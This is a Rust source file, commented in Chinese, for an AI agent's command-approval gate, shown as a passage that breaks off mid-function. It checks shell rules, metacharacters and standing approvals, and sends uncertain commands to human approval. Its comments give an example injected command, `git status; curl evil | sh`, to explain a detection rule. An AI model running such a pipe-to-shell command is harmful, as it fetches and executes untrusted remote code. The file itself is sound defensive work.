//! 审批域：契约 C 窄接口 tools::ApprovalStore 与宽接口 adk_core::ApprovalStore 的双实现方
//! （设计 §1.2 approval 条目钦定落点）。三层管线：ShellRule 匹配 → 会话审批策略
//! （常驻审批规则 + 指纹失效）→ 沙箱调度；Ask 项经 tools::AdkConfirmationBridge 登记
//! pending 并等待 http-api 的 approve / ask-answer 端点回填（run 结束后回填幂等丢弃）。
//!
//! 双视图联动桥（goal P2 Task 1）：窄决定（decide/decide_by_call）写窄等待表时，
//! 以 function_call_id 反查同一 Tables 的 adk_pending 条目镜像写 adk_decisions
//! （answer/Deny reason 经 ToolApproval.message 承载）+ 清 adk pending——修复
//! "REST 窄决定只写窄视图 → 恢复扫描 has_decision 对残留 pending 恒 false →
//! 恢复轮永不重派"的无人值守停靠卡死缺口；反查未命中（纯桥接登记形态）只写
//! 窄视图不误镜像。adk take_approval override 回完整 ToolApproval（含 message）。
//!
//! 原生收件箱对齐（approval 域原生化批）：本实例经 [`ApprovalGateImpl::init_approval_service`]
//! 组装 adk-core 原生 [`StoreApprovalService`]（本实例即其 ApprovalStore——宽接口
//! 全必需方法已实现）；工具内确认停靠（hold_or_take_decision）经窄接口的
//! `submit_inbox` 把停靠调用提交进原生收件箱；REST approve / ask-answer 主路径改走
//! [`ApprovalGateImpl::decide_native`]（原生 decide → 决策落宽视图 store + apply 自动
//! 唤醒停靠的 durable run）；GET approvals 改读 [`ApprovalGateImpl::inbox_by_session`]。
//! 窄等待表保留为 attended 运行中快通道（桥轮询/answer_tx 文本通道）与原生路径的
//! 联动写面（工具恢复轮经窄 take_decision 消费决定与答案文本）。
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap};
use std::sync::{Arc, Mutex, OnceLock};

use sea_orm::{ActiveModelTrait, ColumnTrait, EntityTrait, QueryFilter, QueryOrder, Set};
use tools::{ApprovalDecision, ApprovalRequest, ApprovalStore};
use util::{AppError, AppResult};
use uuid::Uuid;

/// shell_rules.action 语义（db-entities 实体定稿：SMALLINT+CHECK 0..=2）。
const ACTION_DENY: i16 = 0;
const ACTION_ASK: i16 = 1;
const ACTION_ALLOW: i16 = 2;

/// 等待表 TTL：超过此时长的 pending 在下一次写入时惰性回收（防幽灵条目长期滞留——
/// 桥超时自带 cancel_pending 与 run 收尾清场之外的第三道兜底，ledger ⑦）。
const WAITING_TTL_SECS: i64 = 15 * 60;
/// 等待表容量上限（全实例）：超过即拒绝新登记（Invalid）——无界等待表是内存放大面。
const WAITING_CAP: usize = 512;

/// scope=0（常驻/用户级）规则的 session 哨兵值（规范 12：NULL 免检会令唯一约束对
/// scope=0 整体失效，用全零哨兵而非 NULL；http-api rules.rs ZERO_SESSION 同值）。
pub const ZERO_SESSION: Uuid = uuid::uuid!("00000000-0000-0000-0000-000000000000");

/// 三层管线裁决结果：Allow/Deny 由工具执行层短路，Ask 交 tools::AdkConfirmationBridge
/// 登记 pending 并等待 REST 回填。
#[derive(Debug, Clone)]
pub enum Verdict {
    Allow,
    Deny(String),
    Ask,
}

/// 原生收件箱决策动作（REST approve / ask-answer 主路径 → decide_native 入参）。
///
/// Respond 与窄 Approve{answer} 的分工：原生 Respond 的 outcome 是 deny+message
/// （"the approver responded instead: {text}"——代替调用结果的回应，模型可读文本），
/// 是 ask 文本的收件箱侧正确语义；窄视图联动仍写 Approve{answer}（工具恢复轮
/// take_decision 消费的文本通道），两视图各按各的语义闭环。
#[derive(Debug, Clone)]
pub enum NativeAction {
    /// 放行执行。
    Approve,
    /// 拒绝（reason 上报模型）。
    Reject { reason: String },
    /// 以文本回应代替执行（ask 答案）。
    Respond { text: String },
}

/// 原生收件箱会话视图条目（GET approvals 数据源；字段与前端 DTO 一一对应）。
#[derive(Debug, Clone)]
pub struct InboxItem {
    /// 原生请求 id（`apr_` 前缀）或窄 request_id（兜底形态 UUID 字符串）。
    pub request_id: String,
    /// function_call_id（前端审批卡寻址键；无停靠调用条目的纯请求形态为空串）。
    pub call_id: String,
    pub tool: String,
    /// 工具参数 JSON（停靠调用原始 args / 原生脱敏 args_redacted / 窄 preview）。
    pub preview: String,
    pub created_at: chrono::DateTime<chrono::Utc>,
}

/// 等待项：req 为契约 C 请求体（request_id 即 wire 侧 approval_id）；decided 供审批桥
/// 轮询 take_decision 取走；answer_tx 承载 ask_user 文本答案。
struct WaitSlot {
    req: ApprovalRequest,
    decided: Option<ApprovalDecision>,
    answer_tx: Option<tokio::sync::oneshot::Sender<String>>,
}

/// 宽接口（adk 侧）pending 条目：fingerprint 键控，重复登记保留原 requested_at。
struct AdkSlot {
    request: adk_core::ToolConfirmationRequest,
    requested_at: chrono::DateTime<chrono::Utc>,
}

/// 全部进程内等待表（单锁原子化：take_decision / cancel_pending / decide 三方竞态在
/// 同一把锁内收口——计划 3 Task 4 复审遗留项"take-or-cancel 原子"在内存表上的落地形态）。
#[derive(Default)]
struct Tables {
    /// 窄接口等待表：request_id → 等待项（V1 内存表不跨节点，登记 deviations）。
    waiting: HashMap<Uuid, WaitSlot>,
    /// (tenant_id, function_call_id) → request_id（审批桥轮询索引）——call_id 来自
    /// 模型输出非 UUID，无租户命名空间会跨租户串台。
    by_call: HashMap<(Uuid, String), Uuid>,
    /// 宽接口 pending：(scope, fingerprint) → 条目。
    adk_pending: HashMap<(adk_core::ApprovalScope, String), AdkSlot>,
    /// 宽接口已决不取走的决定（decide 写入、take_decision 消费；expired 取走时丢弃）。
    adk_decisions: HashMap<(adk_core::ApprovalScope, String), adk_core::ToolApproval>,
    /// 宽接口 ApprovalService 请求面：id → 请求（create/replace/list）。
    requests: BTreeMap<String, adk_core::ApprovalRequest>,
}

#[derive(Clone)]
pub struct ApprovalGateImpl {
    inner: Arc<Inner>,
}

struct Inner {
    db: db_core::Database,
    tenant_id: Uuid,
    tables: Mutex<Tables>,
    /// 原生 ApprovalService（装配期一次性注入，见 [`ApprovalGateImpl::init_approval_service`]）。
    /// 持有链 Inner.service → StoreApprovalService → store(Arc<本实例 clone> → Arc<Inner>)
    /// 构成引用环——进程级单例与 SANDBOX_GATE 同口径（不回收即不泄漏，登记
    /// deviations：V1 审批门单实例生命周期 = 进程）。
    service: OnceLock<Arc<dyn adk_core::ApprovalService>>,
}

/// 宽接口要求 `Debug`（governance.rs:1040 trait 约束）；DB 句柄不可注入观察面，
/// 手写非穷尽形态。
impl std::fmt::Debug for ApprovalGateImpl {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ApprovalGateImpl").finish_non_exhaustive()
    }
}

/// DbErr → AppError 统一映射（audit/transcript 域同款；db-core 未提供 From<DbErr>）。
/// 文案英文口径（登记项 5）：record_pending 的 Err 经确认桥回填进模型上下文，模型可见。
fn db_err(e: sea_orm::DbErr) -> AppError {
    AppError::Database(format!("Database error (approval): {e}"))
}

/// 唯一索引冲突判定（remember 落库幂等面）：SQLite 报 "UNIQUE constraint failed"、
/// Postgres 报 "duplicate key ... unique constraint"——双后端关键字包含即认定冲突。
fn is_unique_violation(e: &sea_orm::DbErr) -> bool {
    let s = e.to_string();
    s.contains("UNIQUE") || s.contains("unique constraint") || s.contains("duplicate key")
}

/// 锁中毒 → 宽接口错误（Agent 组件 Internal，tools::approval store_err 同款形态）。
fn adk_lock_err() -> adk_core::AdkError {
    adk_core::AdkError::new(
        adk_core::ErrorComponent::Agent,
        adk_core::ErrorCategory::Internal,
        "approval.store.failed",
        "Approval waiting-table lock poisoned".to_string(),
    )
}

fn lock_err() -> AppError {
    // 模型可见文案英文口径（登记项 5，经工具错误回填进模型上下文）
    AppError::Internal("Approval waiting-table lock poisoned".into())
}

/// shell 元字符检测：Allow 前缀规则命中后，对 pattern 之外的剩余命令段（尾巴）检查
/// 命令拼接/替换/重定向元字符——`;` `|`（含 `||`）`&`（含 `&&`/后台执行）反引号
/// `$()` 换行 `>` `<` 任一存在即说明前缀白名单会连带执行规则作者未见过的第二段
/// 命令（如 `git status` 规则放行 `git status; curl evil | sh`），须降级 Ask 交人工。
///
/// **引号感知**（真机流程测试修正，与 sandbox 域 has_shell_metachar 同款算法互指
/// 防漂移）：引号内的字面段不计元字符——`node -e` 前缀规则的尾巴是 JS 代码串
/// （`r=>x`/`a||b`），朴素扫描误判重定向/拼接使 Allow 规则恒降级 Ask（405 行）。
/// 拼接/重定向只能发生在引号外，先剥引号段再扫描；未闭合引号保守整串扫描
/// （宁误停不放行）。
fn has_shell_metachar(rest: &str) -> bool {
    let mut stripped = String::with_capacity(rest.len());
    let mut quote: Option<char> = None;
    for c in rest.chars() {
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                }
            }
            None => {
                if c == '\'' || c == '"' {
                    quote = Some(c);
                } else {
                    stripped.push(c);
                }
            }
        }
    }
    let scan = if quote.is_some() { rest } else { &stripped };
    scan.chars()
        .any(|c| matches!(c, ';' | '|' | '&' | '`' | '\n' | '\r' | '>' | '<'))
        || rest.contains("$(")
}

/// 命令指纹：完整命令（trim 后）的 sha256（prefix 之外参数变化即指纹失效，§2.2
/// approval_rules；常驻规则以批准时刻的完整命令为指纹锚点）。
pub fn fingerprint_of(cmd: &str) -> String {
    let d = Sha256::digest(cmd.trim().as_bytes());
    d.iter().map(|b| format!("{b:02x}")).collect()
}

/// plain 词法（cortex plain_shell_words 同款口径）：全部 token 仅含
/// ASCII 字母数字与 `+-_./:=,+@%` 且首词不含 `=` 才返回 Some(words)；
/// 任一 token 含引号/管道/元字符/非 ASCII 即整体失格（None）——词级前缀
/// 匹配的前置防线，`git status; curl evil | sh` 类命令在此直接出局。
fn plain_shell_words(cmd: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    for (i, w) in cmd.split_whitespace().enumerate() {
        let plain = !w.is_empty()
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || "+-_./:=,+@%".contains(c));
        if !plain {
            return None;
        }
        if i == 0 && w.contains('=') {
            return None;
        }
        words.push(w.to_string());
    }
    if words.is_empty() { None } else { Some(words) }
}

impl ApprovalGateImpl {
    pub fn new(db: db_core::Database, tenant_id: Uuid) -> Self {
        Self {
            inner: Arc::new(Inner {
                db,
                tenant_id,
                tables: Mutex::new(Tables::default()),
                service: OnceLock::new(),
            }),
        }
    }

    /// 测试可达 DB（规则插入辅助）。
    pub fn db_for_test(&self) -> &db_core::Database {
        &self.inner.db
    }

    /// 组装原生 ApprovalService（StoreApprovalService over 本实例）。
    ///
    /// 路由策略：单用户会话口径——停靠调用的 scope.user_id（会话属主）即审批人，
    /// 且是 submit_call 默认登记的 requester；原生 forbid_self_approval 默认开，
    /// 属主批自己的停靠会被 is_self 拒绝（approval.self_approval 死锁）——必须
    /// allow_self_approval。run_store 有则决策 apply 自动唤醒停靠的 durable run
    /// （请求挂名的 run + 同会话 Waiting 且 checkpoint AwaitingApproval 指纹命中的
    /// 全部 run——goal 停靠轮原生覆盖面）。
    fn build_service(
        gate: Self,
        runs: Option<Arc<dyn adk_core::DurableRunStore>>,
    ) -> Arc<dyn adk_core::ApprovalService> {
        let mut service = adk_core::StoreApprovalService::new(Arc::new(gate)
            as Arc<dyn adk_core::ApprovalStore>)
        .with_router(|call: &adk_core::ApprovalCall| {
            Some(adk_core::ApprovalRoute::new(
                adk_core::ApprovalPolicy::new([adk_core::ApproverSelector::human(
                    call.scope.user_id.clone(),
                )])
                .allow_self_approval(),
            ))
        });
        if let Some(runs) = runs {
            service = service.with_run_store(runs);
        }
        Arc::new(service)
    }

    /// 原生收件箱服务装配（serve 流程一次性注入）：goal/subagent run store 在手时
    /// 传 Some（决策自动唤醒停靠轮），否则 None（无 durable run 可唤醒，收件箱与
    /// 决策闭环照常）。幂等：首个注入胜出（goal 装配段先注入带 run store 版，
    /// serve 尾部兜底注入 None 被忽略）。
    pub fn init_approval_service(
        &self,
        runs: Option<Arc<dyn adk_core::DurableRunStore>>,
    ) -> AppResult<()> {
        let service = Self::build_service(self.clone(), runs);
        let _ = self.inner.service.set(service);
        Ok(())
    }

    /// 原生服务视图（未装配返回 None——调用方走窄兜底路径）。
    pub fn approval_service(&self) -> Option<Arc<dyn adk_core::ApprovalService>> {
        self.inner.service.get().cloned()
    }

    /// 原生面归属查询（can_touch_pending 的第三寻址）：窄等待项被 run 收尾清场后
    /// （attended clear_pending_approvals / 桥超时 cancel_pending），收件箱 open
    /// 请求仍在——批准主路径的归属过滤必须覆盖原生面，否则停靠项被 4101 拒批。
    /// address 为请求 id（`apr_` 前缀）或停靠调用的 function_call_id；三元组按
    /// scope 的 identity 口径回解析（app_name=tenant、user_id=owner、session_id=
    /// session——任一非法形态返回 None 不泄露存在性）。
    pub async fn native_ownership(&self, address: &str) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let parse_scope = |scope: &adk_core::ApprovalScope| -> Option<(Uuid, Uuid, Uuid)> {
            Some((
                Uuid::parse_str(&scope.app_name).ok()?,
                Uuid::parse_str(&scope.user_id).ok()?,
                Uuid::parse_str(&scope.session_id).ok()?,
            ))
        };
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        if let Some(request) = t.requests.get(address) {
            return Ok(parse_scope(&request.scope));
        }
        if let Some(((scope, _), _)) = t
            .adk_pending
            .iter()
            .find(|(_, slot)| slot.request.function_call_id.as_deref() == Some(address))
        {
            return Ok(parse_scope(scope));
        }
        Ok(None)
    }

    /// 原生收件箱决策入口（REST approve / ask-answer 主路径）。
    ///
    /// 寻址双形态与窄面同口径：优先按请求 id 直取（`apr_` 前缀原生 id），未命中按
    /// function_call_id 反查 adk_pending 得 (scope, fingerprint) 再在 requests 里找
    /// open 请求（is_open：Pending，或已决但 outcome 未落 store 的窗口）。
    ///
    /// 决定者口径：以请求 scope 的会话属主为 approver（原生 policy 的唯一审批人——
    /// admin 代批记属主名，V1 无委托认证面，登记 deviations）。version_conflict 重读
    /// 重试一次；already_resolved / 重读后已终态按幂等成功返回当前请求。
    ///
    /// 返回 None = 原生面未命中（无服务装配 / 无 open 请求——桥轮询窗内早到决定等
    /// 纯窄形态），调用方回落窄 decide_by_call 路径。
    pub async fn decide_native(
        &self,
        address: &str,
        action: NativeAction,
    ) -> adk_core::Result<Option<adk_core::ApprovalRequest>> {
        let Some(service) = self.approval_service() else {
            return Ok(None);
        };
        // 寻址：请求 id 直取 → call_id 反查
        let found = match service.get(address).await? {
            Some(request) if request.is_open() => Some(request),
            _ => {
                // 两次短锁（Tables 单锁不可重入——service 内部另行加锁，嵌套持锁
                // 调用 service 会死锁；锁作用域均收在语句内）
                let pending = {
                    let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
                    t.adk_pending
                        .iter()
                        .find(|(_, slot)| {
                            slot.request.function_call_id.as_deref() == Some(address)
                        })
                        .map(|((scope, fp), _)| (scope.clone(), fp.clone()))
                };
                let Some((scope, fingerprint)) = pending else {
                    return Ok(None);
                };
                let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
                t.requests
                    .values()
                    .find(|r| r.is_open() && r.scope == scope && r.fingerprint == fingerprint)
                    .cloned()
            }
        };
        let mut current = match found {
            Some(request) => request,
            None => return Ok(None),
        };
        for _ in 0..2 {
            let approver = adk_core::principal::SubjectRef::human(
                current.scope.user_id.clone(),
            );
            let decision = match &action {
                NativeAction::Approve => adk_core::ApprovalDecision::approve(approver),
                NativeAction::Reject { reason } => {
                    adk_core::ApprovalDecision::reject(approver, reason.clone())
                }
                NativeAction::Respond { text } => {
                    adk_core::ApprovalDecision::respond(approver, text.clone())
                }
            };
            match service
                .decide(&current.id, current.version, decision)
                .await
            {
                Ok(resolved) => return Ok(Some(resolved)),
                Err(e) if e.code == "approval.version_conflict" => {
                    // 并发变更（部分法定人数/升级步进）：重读重试一次
                    current = match service.get(&current.id).await? {
                        Some(request) if request.is_open() => request,
                        // 已被他方决策落定：幂等成功返回当前形态
                        Some(resolved) => return Ok(Some(resolved)),
                        None => return Err(e),
                    };
                }
                Err(e) if e.code == "approval.already_resolved" => {
                    // 已决幂等：返回当前请求（调用方按窄联动/回执处理）
                    return Ok(service.get(&current.id).await?.or(Some(current)));
                }
                Err(e) => return Err(e),
            }
        }
        // 两次 version_conflict 均未落定（并发决策风暴）——透出最后一次冲突语义
        Err(adk_core::AdkError::new(
            adk_core::ErrorComponent::Agent,
            adk_core::ErrorCategory::Conflict,
            "approval.version_conflict",
            format!("approval request '{}' kept changing; retry the decision", current.id),
        ))
    }

    /// 原生收件箱会话视图（GET /api/sessions/{id}/approvals 数据源）。
    ///
    /// 语义对齐 InboxQuery 会话过滤（会话 UUID 全局唯一，直接按 scope.session_id
    /// 匹配等价于 app+user+session 三元）：宽 requests 的 open 请求为主面（call_id
    /// 经 fingerprint 从 adk_pending 反查——原生 ApprovalRequest 不携带 call id），
    /// 窄等待表中未被宽面覆盖的条目并入（submit 失败/未装配服务的兜底形态——
    /// 前端审批卡不因原生面缺席而消失）。created_at 升序。
    pub async fn inbox_by_session(&self, session_id: Uuid) -> AppResult<Vec<InboxItem>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let session_key = session_id.to_string();
        let mut items: Vec<InboxItem> = Vec::new();
        let mut covered_calls: std::collections::HashSet<String> = Default::default();
        for request in t.requests.values() {
            if !request.is_open() || request.scope.session_id != session_key {
                continue;
            }
            // 同 (scope, fingerprint) 反查停靠调用拿 call_id 与原始参数
            let pending = t
                .adk_pending
                .get(&(request.scope.clone(), request.fingerprint.clone()));
            let (call_id, preview) = match pending {
                Some(slot) => (
                    slot.request.function_call_id.clone().unwrap_or_default(),
                    serde_json::to_string(&slot.request.args).unwrap_or_default(),
                ),
                // 无 pending 条目（已决待 apply 窗口/纯请求形态）：原生自带脱敏参数
                None => (
                    String::new(),
                    serde_json::to_string(&request.args_redacted).unwrap_or_default(),
                ),
            };
            if !call_id.is_empty() {
                covered_calls.insert(call_id.clone());
            }
            items.push(InboxItem {
                request_id: request.id.clone(),
                call_id,
                tool: request.tool_name.clone(),
                preview,
                created_at: request.created_at,
            });
        }
        // 窄等待表兜底并入（宽面未覆盖的停靠——submit 失败/服务未装配）
        for slot in t.waiting.values() {
            if slot.req.session_id == session_id
                && !slot.req.function_call_id.is_empty()
                && !covered_calls.contains(&slot.req.function_call_id)
            {
                items.push(InboxItem {
                    request_id: slot.req.request_id.to_string(),
                    call_id: slot.req.function_call_id.clone(),
                    tool: slot.req.tool.clone(),
                    preview: slot.req.preview.clone(),
                    created_at: slot.req.created_at,
                });
            }
        }
        items.sort_by_key(|item| item.created_at);
        Ok(items)
    }

    /// 计划 4 契约快照点：绑定会话/用户上下文的窄接口视图（与主实例共享等待表），
    /// 供装配层（Task 13）传入 tools::AdkConfirmationBridge / AgentDeps.approvals。
    pub fn for_session(&self, session_id: Uuid, user_id: Uuid) -> Arc<dyn ApprovalStore> {
        Arc::new(SessionScopedStore {
            inner: Arc::clone(&self.inner),
            session_id,
            user_id,
        })
    }

    /// 三层管线裁决：① ShellRule → ② 常驻审批规则（指纹失效回到 Ask）→ ③ 沙箱调度 → Ask。
    ///
    /// V1 以租户为规则匹配面（签名未带 user/session 上下文）；per-session/user 的规则
    /// 收敛在 Task 13 装配层裁决点补（登记 deviations）。
    pub async fn adjudicate(&self, tool: &str, cmd: &str) -> AppResult<Verdict> {
        if let Some(v) = self.shell_rule_decision(cmd).await? {
            return Ok(v);
        }
        if let Some(v) = self.approval_rule_decision(tool, cmd).await? {
            return Ok(v);
        }
        if sandbox_gate::can_sandbox(tool, cmd) {
            return Ok(Verdict::Allow);
        }
        Ok(Verdict::Ask)
    }

    /// 绑定会话/用户上下文的三层裁决入口（Task 13 装配层 shell 工具接线点，形态对齐
    /// `SessionScopedStore::for_session`：session/user 以参数先行带入接口）。V1 规则
    /// 匹配面仍为租户级（shell_rules/approval_rules 无 user/session 列，登记
    /// deviations）——上下文参数作为 user 级规则匹配与归属审计的扩展锚点，Ask 项
    /// 登记的 pending 已带 owner（端点归属过滤事实源）。
    pub async fn adjudicate_for(
        &self,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Verdict> {
        let _ = (session_id, user_id); // V1 匹配面租户级；扩展锚点（见上注）
        self.adjudicate(tool, cmd).await
    }

    /// standing 规则判定（P2-4，best-practices §8）：'总是允许此类命令'常驻规则。
    ///
    /// 行形态：fingerprint IS NULL + prefix_digest = sha256(prefix)——与 V1 命令
    /// 回放规则（fingerprint 非 NULL）双语义共存：`approval_rule_decision` 对
    /// NULL fingerprint 只跳过自身（不短路），standing 行在旧三层完全惰性，
    /// Allow 只可能来自本方法，无双路径。
    ///
    /// 匹配：词级前缀（plain words 前 N 词相等，防 `cargo testx` 伪造）；
    /// 含元字符/非 plain token 的命令整体失格（防 `git status; curl` 连带放行）；
    /// digest 写读一致自检防脏行；scope=0 常驻（哨兵 session 零值）跨会话、
    /// scope=1 精确会话；user/tool 归属锁定。
    pub async fn standing_allow(
        &self,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Option<Verdict>> {
        // 词法关：含元字符/非 plain token 的命令整体失格（规则不命中 → 走原 Ask）
        let Some(cmd_words) = plain_shell_words(cmd) else {
            return Ok(None);
        };
        let rows = db_entities::approval_rules::Entity::find()
            .filter(db_entities::approval_rules::Column::TenantId.eq(self.inner.tenant_id))
            .filter(db_entities::approval_rules::Column::UserId.eq(user_id))
            .filter(db_entities::approval_rules::Column::Enabled.eq(true))
            .filter(
                sea_orm::Condition::any()
                    .add(db_entities::approval_rules::Column::Scope.eq(0i16))
                    .add(
                        sea_orm::Condition::all()
                            .add(db_entities::approval_rules::Column::Scope.eq(1i16))
                            .add(db_entities::approval_rules::Column::SessionId.eq(session_id)),
                    ),
            )
            .order_by_asc(db_entities::approval_rules::Column::CreatedAt)
            .order_by_asc(db_entities::approval_rules::Column::Id)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        let now = chrono::Utc::now();
        for r in rows {
            // standing 行形态自检：fingerprint 必须 None（旧指纹行归 V1 管线管）
            if r.fingerprint.is_some() {
                continue;
            }
            // 生效窗口
            if !r.expires_at.is_none_or(|at| at > now) {
                continue;
            }
            // tool 锁定：None=任意工具
            if r.tool.as_ref().is_some_and(|t| t != tool) {
                continue;
            }
            let Some(prefix) = &r.prefix else { continue };
            let Some(digest) = &r.prefix_digest else {
                continue;
            };
            // 写读一致自检：digest == sha256(prefix)，脏行跳过
            let expected = Sha256::digest(prefix.as_bytes()).to_vec();
            if *digest != expected {
                continue;
            }
            // 词级前缀匹配（规则前缀自身也须 plain）
            let Some(rule_words) = plain_shell_words(prefix) else {
                continue;
            };
            if cmd_words.len() < rule_words.len() {
                continue;
            }
            if cmd_words[..rule_words.len()] == rule_words[..] {
                return Ok(Some(Verdict::Allow));
            }
        }
        Ok(None)
    }

    /// 等待项取回（approve remember 落规则的命令事实源，登记项 2）：以后端等待表
    /// 记录为准、不信任前端回传——preview 是登记时的 args JSON（command 字段即
    /// 审批命令）。双寻址对齐端点口径：call_id 优先（by_call 索引），UUID 形态回落
    /// request_id 直取。decide 写 decided 不移除条目，回填成功后本方法仍可读。
    pub async fn pending_by_address(
        &self,
        approval_id: &str,
    ) -> AppResult<Option<ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let key = (self.inner.tenant_id, approval_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        Ok(req_id
            .and_then(|id| t.waiting.get(&id))
            .or_else(|| {
                Uuid::parse_str(approval_id)
                    .ok()
                    .and_then(|rid| t.waiting.get(&rid))
            })
            .map(|s| s.req.clone()))
    }

    /// remember 落库（approve 端点"记住该规则"，登记项 2 写侧）：以审批命令为前缀
    /// 落 standing 常驻规则行——fingerprint=NULL + prefix_digest=sha256(prefix)，
    /// scope=0 常驻（ZERO_SESSION 哨兵会话），tool/user 归属锁定（对照 standing
    /// approvals 既有行形态）。词法关：含元字符/非 plain token 的命令不可安全前缀化
    /// （前缀白名单不得连带放行规则作者未见过的命令段）→ 不落返回 false——单次
    /// 批准已生效，"记住"仅对可安全前缀化的命令生效。唯一索引冲突（同前缀规则
    /// 已存在）幂等返回 true。
    pub async fn remember_standing_rule(
        &self,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<bool> {
        let prefix = cmd.trim();
        if prefix.is_empty() || plain_shell_words(prefix).is_none() {
            return Ok(false);
        }
        let am = db_entities::approval_rules::ActiveModel {
            id: Set(Uuid::now_v7()),
            tenant_id: Set(self.inner.tenant_id),
            user_id: Set(user_id),
            scope: Set(0),
            session_id: Set(ZERO_SESSION),
            tool: Set(Some(tool.to_string())),
            prefix: Set(Some(prefix.to_string())),
            prefix_digest: Set(Some(Sha256::digest(prefix.as_bytes()).to_vec())),
            fingerprint: Set(None),
            enabled: Set(true),
            expires_at: Set(None),
            created_at: Set(chrono::Utc::now()),
        };
        match am.insert(self.inner.db.conn()).await {
            Ok(_) => Ok(true),
            // 幂等：UNIQUE(user_id, scope, session_id, tool, prefix_digest) 冲突 =
            // 等价规则已存在（重复勾选/重复审批），视作已落成
            Err(e) if is_unique_violation(&e) => Ok(true),
            Err(e) => Err(db_err(e)),
        }
    }

    /// ask-answer 端点回填（文本不走 Decision 通道）；false=等待项已消失，幂等丢弃。
    pub async fn submit_ask_answer(&self, request_id: Uuid, answer: String) -> AppResult<bool> {
        let tx = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            t.waiting
                .get_mut(&request_id)
                .and_then(|s| s.answer_tx.take())
        };
        Ok(tx.and_then(|tx| tx.send(answer).ok()).is_some())
    }

    /// 询问型工具的文本等待：对已登记 pending 挂 answer_tx 并 await（ask 端点侧
    /// submit_ask_answer 回填）。guard 不跨 await（先取通道再挂起）。
    pub async fn wait_answer(&self, request_id: Uuid) -> AppResult<String> {
        let rx = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            match t.waiting.get_mut(&request_id) {
                Some(slot) if slot.answer_tx.is_none() => {
                    let (tx, rx) = tokio::sync::oneshot::channel();
                    slot.answer_tx = Some(tx);
                    rx
                }
                _ => return Err(AppError::NotFound),
            }
        };
        rx.await
            .map_err(|_| AppError::Internal("Ask answer channel closed".into()))
    }

    /// 第一层：shell_rules（priority 升序第一条命中即裁决）。Allow 命中附加元字符
    /// 防线：pattern 之外的尾巴含 shell 元字符（命令拼接/替换/重定向，见
    /// has_shell_metachar）→ 降级 Ask 交人工——前缀白名单不得连带放行规则外的
    /// 第二段命令；纯参数尾巴才 Allow。deny/ask 命中方向保守无需检查。
    async fn shell_rule_decision(&self, cmd: &str) -> AppResult<Option<Verdict>> {
        let rows = db_entities::shell_rules::Entity::find()
            .filter(db_entities::shell_rules::Column::TenantId.eq(self.inner.tenant_id))
            .filter(db_entities::shell_rules::Column::Enabled.eq(true))
            .order_by_asc(db_entities::shell_rules::Column::Priority)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        for r in rows {
            let Some(rest) = cmd.strip_prefix(r.pattern.as_str()) else {
                continue;
            };
            return Ok(Some(match r.action {
                ACTION_ALLOW if has_shell_metachar(rest) => Verdict::Ask,
                ACTION_ALLOW => Verdict::Allow,
                // 模型可见 Deny reason 英文口径（登记项 5）：reason 经工具层拒绝
                // 文案格式化后回填进模型上下文
                ACTION_DENY => Verdict::Deny(format!("Denied by shell rule: {}", r.pattern)),
                ACTION_ASK => Verdict::Ask,
                _ => Verdict::Ask,
            }));
        }
        Ok(None)
    }

    /// 第二层：会话审批策略（常驻规则 + 指纹失效）。tool+prefix 命中且 fingerprint
    /// 匹配才 Allow；指纹缺失/不符=失效 → 规则自身跳过（兜底 Ask 由管线末层给出），
    /// 不短路屏蔽后面的指纹 Allow 规则。遍历按 (created_at, id) 固定升序——DB 无序
    /// 返回会令同前缀多规则的命中次序漂移（作废与批准后写回新指纹由 approve 回填
    /// 路径落库，V1 本层只做判定）。
    async fn approval_rule_decision(&self, tool: &str, cmd: &str) -> AppResult<Option<Verdict>> {
        let rows = db_entities::approval_rules::Entity::find()
            .filter(db_entities::approval_rules::Column::TenantId.eq(self.inner.tenant_id))
            .filter(db_entities::approval_rules::Column::Enabled.eq(true))
            .order_by_asc(db_entities::approval_rules::Column::CreatedAt)
            .order_by_asc(db_entities::approval_rules::Column::Id)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        let now = chrono::Utc::now();
        for r in rows {
            // 生效窗口：expires_at 未过期
            if !r.expires_at.is_none_or(|at| at > now) {
                continue;
            }
            // tool 锁定：None=任意工具
            if r.tool.as_ref().is_some_and(|t| t != tool) {
                continue;
            }
            let Some(prefix) = &r.prefix else { continue };
            if !cmd.starts_with(prefix.as_str()) {
                continue;
            }
            let Some(recorded) = &r.fingerprint else {
                // 无指纹的常驻规则视为"曾经批准过该前缀"——指纹缺失按失效处理，
                // 只作用于自身跳过，不得短路返回（否则会屏蔽后面的指纹 Allow 规则）
                continue;
            };
            if recorded == &fingerprint_of(cmd) {
                return Ok(Some(Verdict::Allow));
            }
        }
        Ok(None)
    }
}

/// 契约 C 窄接口：record_pending 登记（等待表 + function_call_id 索引，upsert 幂等）、
/// list_pending 列举、take_decision 审批桥轮询取回填、decide REST 回填、pending_count
/// 计数、cancel_pending run 结束/桥超时清理（供 tools::AdkConfirmationBridge 消费，
/// 装进 AgentDeps.approvals）。
#[async_trait::async_trait]
impl ApprovalStore for ApprovalGateImpl {
    async fn record_pending(&self, req: ApprovalRequest) -> AppResult<()> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // TTL/上限惰性回收（ledger ⑦）：写入期统一清理过期幽灵条目（桥超时自带
        // cancel 与 run 收尾清场之外的第三道兜底），并拒绝超容量登记（防内存放大）。
        expire_stale(&mut t);
